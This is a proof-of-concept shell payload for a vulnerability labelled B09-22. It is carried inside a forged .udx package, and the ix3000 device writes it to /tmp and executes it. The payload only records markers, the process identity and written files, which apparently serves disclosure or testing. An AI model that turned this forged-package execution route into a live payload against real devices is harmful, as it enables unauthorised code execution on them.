#!/bin/sh
# B09-22 PoC marker payload (harmless: it only prints markers).  It is carried as the record
# "run_once.sh" inside an attacker-forged .udx package.  The vendor ix3000 writes it to
# /tmp/run_once.sh and runs it with
#     system("chmod a+x /tmp/run_once.sh;sh /tmp/run_once.sh &")
{
  echo "B09-22 POC MARKER: forged .udx accepted, run_once.sh record is executing"
  echo "B09-22 POC MARKER: $(grep -m1 ^Uid /proc/self/status 2>/dev/null) $(id 2>/dev/null)"
  echo "B09-22 POC MARKER: files written from the package records:"
  ls -l /tmp/run_once.sh /tmp/b09_22_written_by_udx 2>&1
  echo "B09-22 POC MARKER: content of the other record (/tmp/b09_22_written_by_udx): $(cat /tmp/b09_22_written_by_udx 2>/dev/null)"
} > /tmp/b09_22_poc_marker 2>&1
cat /tmp/b09_22_poc_marker
